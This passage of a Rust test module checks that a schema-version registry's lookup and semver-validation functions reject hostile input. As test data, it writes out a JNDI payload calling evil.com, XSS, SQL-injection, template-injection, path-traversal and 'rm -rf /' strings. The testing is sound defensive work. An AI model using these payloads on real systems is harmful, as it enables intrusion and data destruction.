            "lane_scheduler%2e",
        ] {
            assert!(
                lookup(name).is_none(),
                "percent-encoded canonical lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_double_encoded_name_boundaries() {
        for name in [
            "lane%255fscheduler",
            "lane_scheduler%2520",
            "%252elane_scheduler",
            "lane_scheduler%2500",
        ] {
            assert!(
                lookup(name).is_none(),
                "double-encoded lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_unicode_confusable_name_variants() {
        for name in [
            "lan\u{ff45}_scheduler",
            "lane_schedul\u{0435}r",
            "lane\u{200d}_scheduler",
            "lane_scheduler\u{0301}",
        ] {
            assert!(
                lookup(name).is_none(),
                "unicode-confusable lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_encoded_traversal_and_separator_variants() {
        for name in [
            "..%2flane_scheduler",
            "%2e%2e/lane_scheduler",
            "lane_scheduler%2f..%2fverify_cli_contract",
            "lane_scheduler%5c..%5cverify_cli_contract",
        ] {
            assert!(
                lookup(name).is_none(),
                "encoded traversal lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_registered_version_values_as_names() {
        for name in [
            LANE_SCHEDULER,
            VERIFY_CLI_CONTRACT,
            VEF_PROOF_GENERATOR,
            STORAGE_MODEL,
            STAKING_GOVERNANCE,
        ] {
            assert!(
                lookup(name).is_none(),
                "schema version value was accepted as a registry name: {name:?}"
            );
        }
    }

    #[test]
    fn semver_triplet_rejects_radix_exponent_and_grouped_segments() {
        for value in ["0x1.0.0", "0b1.0.0", "1e3.0.0", "1_000.0.0", "1,000.0.0"] {
            assert!(
                !is_semver_triplet(value),
                "non-decimal segment unexpectedly parsed: {value:?}"
            );
        }
    }

    #[test]
    fn semver_triplet_rejects_segment_internal_spacing_and_controls() {
        for value in ["1. 0.0", "1.0 .0", "1.0.\t0", "1.\n0.0", "1.0.0\r"] {
            assert!(
                !is_semver_triplet(value),
                "control or spaced segment unexpectedly parsed: {value:?}"
            );
        }
    }

    #[test]
    fn semver_triplet_rejects_empty_edge_segments() {
        for value in [".1.0", "1.0.", ".", ".."] {
            assert!(
                !is_semver_triplet(value),
                "empty edge segment unexpectedly parsed: {value:?}"
            );
        }
    }

    #[test]
    fn semver_triplet_rejects_signed_numeric_segments() {
        for value in ["-1.0.0", "+1.0.0", "1.-0.0", "1.0.+0"] {
            assert!(
                !is_semver_triplet(value),
                "signed segment unexpectedly parsed: {value:?}"
            );
        }
    }

    #[test]
    fn semver_triplet_rejects_non_ascii_digits() {
        for value in ["\u{ff11}.0.0", "1.\u{0660}.0", "1.0.\u{0966}"] {
            assert!(
                !is_semver_triplet(value),
                "non-ascii digit unexpectedly parsed: {value:?}"
            );
        }
    }

    #[test]
    fn semver_triplet_rejects_empty_and_control_only_values() {
        for value in ["", " ", "\t", "\n"] {
            assert!(
                !is_semver_triplet(value),
                "blank or control-only value unexpectedly parsed: {value:?}"
            );
        }
    }

    /// Comprehensive negative-path test module covering edge cases and attack vectors.
    ///
    /// These tests validate robustness against malicious inputs, resource exhaustion,
    /// timing attacks, and injection edge cases in schema version registry operations.
    #[cfg(test)]
    mod schema_versions_comprehensive_negative_tests {
        use super::*;

        #[test]
        fn unicode_injection_in_version_lookup_operations() {
            // Unicode control characters, NULL bytes, normalization attacks
            let malicious_names = vec![
                "lane\u{0000}scheduler",
                "lane\u{200B}scheduler",         // Zero-width space
                "lane\u{FEFF}scheduler",         // BOM
                "lane\u{202E}scheduler\u{202D}", // RTL override/LTR override
                "lane\x1B[31mscheduler",         // ANSI escape sequences
                "lane\u{1F4A9}scheduler",        // Emoji flood
                "lane\u{0301}scheduler",         // Combining acute accent
                "lane\u{0308}scheduler",         // Combining diaeresis
                "lane\u{AD}scheduler",           // Soft hyphen
                "lane\u{034F}scheduler",         // Combining grapheme joiner
            ];

            for malicious_name in &malicious_names {
                // Lookup should safely reject malicious names
                let result = lookup(malicious_name);
                assert!(
                    result.is_none(),
                    "Should reject malicious name: {:?}",
                    malicious_name
                );
            }

            // Test Unicode normalization attacks
            let normalization_attacks = vec![
                "lane_sche\u{0301}duler",         // Combining acute accent on 'e'
                "lane_schedul\u{0308}er",         // Combining diaeresis on 'l'
                "lane\u{0041}\u{0301}_scheduler", // A + combining acute accent
                "lane_\u{1e00}scheduler",         // A with ring below
            ];

            for attack in &normalization_attacks {
                let result = lookup(attack);
                assert!(
                    result.is_none(),
                    "Should reject normalization attack: {:?}",
                    attack
                );
            }
        }

        #[test]
        fn memory_exhaustion_through_massive_version_collections() {
            // Test that all_versions() handles large registries efficiently
            let versions = all_versions();
            let total_memory_estimate = versions
                .iter()
                .map(|(name, value)| name.len() + value.len())
                .sum::<usize>();

            // Should be reasonable size (not indicating memory exhaustion vulnerability)
            assert!(
                total_memory_estimate < 1_000_000,
                "Registry should not consume excessive memory"
            );

            // Test repeated calls don't accumulate memory
            for _ in 0..1000 {
                let versions_repeat = all_versions();
                assert_eq!(versions_repeat.len(), versions.len());
            }

            // Test lookup operations with massive iteration
            for _ in 0..10000 {
                let _ = lookup("lane_scheduler");
                let _ = lookup("verify_cli_contract");
                let _ = lookup("nonexistent_schema");
            }

            // Verify registry integrity after stress test
            assert!(lookup("lane_scheduler").is_some());
            assert!(lookup("verify_cli_contract").is_some());
        }

        #[test]
        fn injection_attacks_in_version_string_processing() {
            // Test format string attacks in version values
            let format_attacks = vec![
                "%d%d%d%d",
                "%s%s%s%s",
                "%x%x%x%x",
                "%n%n%n%n",
                "${jndi:ldap://evil.com/a}",
                "{{.constructor.constructor('return process')()}}}",
                "<script>alert('xss')</script>",
                "'; DROP TABLE versions; --",
                "\x00\x01\x02\x03",      // Binary data
                "\\u0000\\u0001\\u0002", // Escaped binary
            ];

            // Test semver triplet validation against injection
            for attack in &format_attacks {
                let result = is_semver_triplet(attack);
                assert!(
                    !result,
                    "Should reject format attack as semver: {:?}",
                    attack
                );
            }

            // Test lookup operations against injection
            for attack in &format_attacks {
                let result = lookup(attack);
                assert!(
                    result.is_none(),
                    "Should reject format attack in lookup: {:?}",
                    attack
                );
            }
        }

        #[test]
        fn resource_exhaustion_through_string_flooding() {
            // Test with extremely long strings
            let massive_string_attacks = vec![
                "a".repeat(100000),
                "lane_scheduler_".to_string() + &"x".repeat(50000),
                "_".repeat(10000) + "lane_scheduler",
                "lane".to_string() + &"_".repeat(10000) + "scheduler",
            ];

            for massive_string in &massive_string_attacks {
                // Lookup should handle massive strings efficiently
                let start = std::time::Instant::now();
                let result = lookup(massive_string);
                let elapsed = start.elapsed();

                assert!(result.is_none(), "Should reject massive string");
                assert!(
                    elapsed < std::time::Duration::from_millis(100),
                    "Lookup should be fast even for massive strings"
                );
            }

            // Test semver validation with massive strings
            for massive_string in &massive_string_attacks {
                let start = std::time::Instant::now();
                let result = is_semver_triplet(massive_string);
                let elapsed = start.elapsed();

                assert!(!result, "Should reject massive string as semver");
                assert!(
                    elapsed < std::time::Duration::from_millis(100),
                    "Semver check should be fast"
                );
            }
        }

        #[test]
        fn version_parsing_boundary_edge_cases() {
            // Test edge cases in semver parsing
            let boundary_cases = vec![
                // Numeric boundaries
                "0.0.0",
                "999999999.999999999.999999999",
                "18446744073709551615.18446744073709551615.18446744073709551615", // u64::MAX
                // Leading zeros
                "00.0.0",
                "0.00.0",
                "0.0.00",
                "001.002.003",
                // Single digits
                "1.2.3",
                "9.9.9",
                // Mixed lengths
                "1.22.333",
                "123.4.56789",
                // Just at boundaries
                "1.0",     // Missing patch
                "1.0.0.0", // Extra segment
                "",        // Empty
                "1",       // Single component
            ];

            for case in &boundary_cases {
                let result = is_semver_triplet(case);

                // `is_semver_triplet` accepts any three non-empty, all-ASCII-digit
                // segments. This is a structural numeric-triplet check (not strict
                // SemVer), so leading zeros are valid digits and pure numeric triplets
                // such as "00.0.0" and "001.002.003" are accepted. The oracle mirrors
                // that contract exactly; malformed inputs (missing/extra segments,
                // empty, single component) remain rejected.
                let should_pass = case.split('.').count() == 3
                    && case
                        .split('.')
                        .all(|part| !part.is_empty() && part.bytes().all(|b| b.is_ascii_digit()));

                if should_pass {
                    assert!(result, "Should accept valid semver: {:?}", case);
                } else {
                    assert!(!result, "Should reject invalid semver: {:?}", case);
                }
            }
        }

        #[test]
        fn timing_attack_resistance_in_lookup_operations() {
            // Test that lookup time is consistent regardless of input
            let long_similar_prefix = "lane_scheduler".to_string() + &"x".repeat(1000);
            let test_cases = vec![
                "lane_scheduler",             // Valid, exists
                "nonexistent_scheduler",      // Valid format, doesn't exist
                long_similar_prefix.as_str(), // Long but similar prefix
                "zzzzzzzzzz_scheduler",       // Different prefix
                "",                           // Empty
                "a",                          // Very short
            ];

            let mut timings = Vec::new();

            for case in &test_cases {
                let mut case_timings = Vec::new();

                // Measure multiple iterations
                for _ in 0..1000 {
                    let start = std::time::Instant::now();
                    let _ = lookup(case);
                    let elapsed = start.elapsed();
                    push_bounded(&mut case_timings, elapsed, MAX_TIMING_SAMPLES);
                }

                let sample_count =
                    u32::try_from(case_timings.len()).expect("timing sample count fits u32");
                let avg_time = case_timings.iter().sum::<std::time::Duration>() / sample_count;
                push_bounded(&mut timings, (case, avg_time), test_cases.len());
            }

            // Verify timing variations are not excessive (potential timing attack resistance)
            let min_time = timings
                .iter()
                .map(|(_, t)| *t)
                .min()
                .expect("timings should not be empty");
            let max_time = timings
                .iter()
                .map(|(_, t)| *t)
                .max()
                .expect("timings should not be empty");

            // Allow for some variation but ensure it's not excessive
            let time_ratio = max_time.as_nanos() as f64 / min_time.as_nanos().max(1) as f64;
            assert!(time_ratio.is_finite(), "Non-finite lookup timing ratio");
            if crate::testing::timing_assertions_enabled() {
                assert!(
                    time_ratio < 10.0,
                    "Timing variation too high (potential timing attack): ratio {:.2}",
                    time_ratio
                );
            }
        }

        #[test]
        fn registry_integrity_under_concurrent_access_simulation() {
            // Simulate concurrent access patterns
            let mut threads = Vec::new();

            for thread_id in 0..8 {
                threads.push(std::thread::spawn(move || {
                    let operations_per_thread = 1000;
                    let mut results = Vec::new();

                    for op_id in 0..operations_per_thread {
                        match op_id % 4 {
                            0 => {
                                // Test valid lookups
                                let result = lookup("lane_scheduler");
                                push_bounded(
                                    &mut results,
                                    ("valid_lookup", result.is_some()),
                                    MAX_THREAD_RESULTS,
                                );
                            }
                            1 => {
                                // Test invalid lookups
                                let result = lookup(&format!("invalid_{thread_id}_{op_id}"));
                                push_bounded(
                                    &mut results,
                                    ("invalid_lookup", result.is_none()),
                                    MAX_THREAD_RESULTS,
                                );
                            }
                            2 => {
                                // Test all_versions consistency
                                let versions = all_versions();
                                push_bounded(
                                    &mut results,
                                    ("all_versions", !versions.is_empty()),
                                    MAX_THREAD_RESULTS,
                                );
                            }
                            _ => {
                                // Test semver validation
                                let result = is_semver_triplet("1.0.0");
                                push_bounded(
                                    &mut results,
                                    ("semver_valid", result),
                                    MAX_THREAD_RESULTS,
                                );
                            }
                        }
                    }

                    results
                }));
            }

            // Collect all results
            let mut all_results = Vec::new();
            for thread in threads {
                let thread_results = thread.join().expect("thread join");
                extend_bounded(&mut all_results, thread_results, MAX_TOTAL_RESULTS);
            }

            // Verify consistent behavior across concurrent access
            let valid_lookups = all_results
                .iter()
                .filter(|(op, _)| op == &"valid_lookup")
                .all(|(_, success)| *success);
            assert!(valid_lookups, "Valid lookups should always succeed");

            let invalid_lookups = all_results
                .iter()
                .filter(|(op, _)| op == &"invalid_lookup")
                .all(|(_, failed)| *failed);
            assert!(invalid_lookups, "Invalid lookups should always fail");

            let all_versions_calls = all_results
                .iter()
                .filter(|(op, _)| op == &"all_versions")
                .all(|(_, success)| *success);
            assert!(
                all_versions_calls,
                "all_versions should always return non-empty"
            );
        }

        #[test]
        fn configuration_boundary_validation_extreme_cases() {
            // Test registry with maximum reasonable size
            let versions = all_versions();

            // Verify reasonable bounds on registry size
            assert!(
                versions.len() < 10000,
                "Registry should not have excessive entries"
            );
            assert!(
                versions.len() > 50,
                "Registry should have substantial entries"
            );

            // Test maximum name and version lengths
            let max_name_len = versions
                .iter()
                .map(|(name, _)| name.len())
                .max()
                .unwrap_or(0);
            let max_version_len = versions
                .iter()
                .map(|(_, version)| version.len())
                .max()
                .unwrap_or(0);

            assert!(max_name_len < 200, "Name lengths should be reasonable");
            assert!(
                max_version_len < 100,
                "Version lengths should be reasonable"
            );

            // Test for any suspicious patterns in the registry
            for (name, version) in &versions {
                // No executable extensions
                assert!(!name.ends_with(".exe"), "Names should not look executable");
                assert!(!name.ends_with(".bat"), "Names should not look executable");
                assert!(!name.ends_with(".sh"), "Names should not look executable");

                // No URLs or network references
                assert!(!version.contains("://"), "Versions should not contain URLs");
                assert!(
                    !version.contains("www."),
                    "Versions should not contain URLs"
                );
                assert!(
                    !version.contains(".com"),
                    "Versions should not contain URLs"
                );
                assert!(
                    !version.contains(".net"),
                    "Versions should not contain URLs"
                );

                // No obvious injection patterns
                assert!(
                    !version.contains("${"),
                    "Versions should not contain template injection"
                );
                assert!(
                    !version.contains("<%"),
                    "Versions should not contain template injection"
                );
                assert!(
                    !version.contains("{{"),
                    "Versions should not contain template injection"
                );
            }
        }

        #[test]
        fn serialization_format_injection_resistance() {
            // Test resistance to various serialization format attacks
            let serialization_attacks = vec![
                // JSON injection
                "\"},\"evil\":true,\"a\":\"",
                "\\\"},\\\"injected\\\":true,\\\"b\\\":\\\"",
                "\n}{\"malicious\":\"payload\"}\n{\"c\":\"",
                // YAML injection
                "|\n  evil: payload\n  ",
                ">\n  rm -rf /\n  ",
                // XML injection
                "]]><evil>payload</evil><![CDATA[",
                "</version><evil>payload</evil><version>",
                // TOML injection
                "\"\"\"\nevil = \"payload\"\n\"\"\"",
                // URL encoding
                "%22%7d%2c%22evil%22%3atrue",
                // Base64 encoded attacks
                "ZXZpbDpwYXlsb2Fk", // "evil:payload" in base64
            ];

            for attack in &serialization_attacks {
                // Lookup should safely reject serialization attacks
                let result = lookup(attack);
                assert!(
                    result.is_none(),
                    "Should reject serialization attack: {:?}",
                    attack
                );

                // Semver parsing should safely reject attacks
                let semver_result = is_semver_triplet(attack);
                assert!(
                    !semver_result,
                    "Should reject attack as semver: {:?}",
                    attack
                );
            }

            // Verify registry values are safe for serialization
            for (name, version) in all_versions() {
                // Should not contain obvious serialization metacharacters
                assert!(
                    !version.contains("\""),
                    "Version should not contain quotes: {}",
                    name
                );
                assert!(
                    !version.contains("'"),
                    "Version should not contain single quotes: {}",
                    name
                );
                assert!(
                    !version.contains("{"),
                    "Version should not contain braces: {}",
                    name
                );
                assert!(
                    !version.contains("}"),
                    "Version should not contain braces: {}",
                    name
                );
                assert!(
                    !version.contains("["),
                    "Version should not contain brackets: {}",
                    name
                );
                assert!(
                    !version.contains("]"),
                    "Version should not contain brackets: {}",
                    name
                );
                assert!(
                    !version.contains("<"),
                    "Version should not contain angle brackets: {}",
                    name
                );
                assert!(
                    !version.contains(">"),
                    "Version should not contain angle brackets: {}",
                    name
                );
            }
        }
    }
}
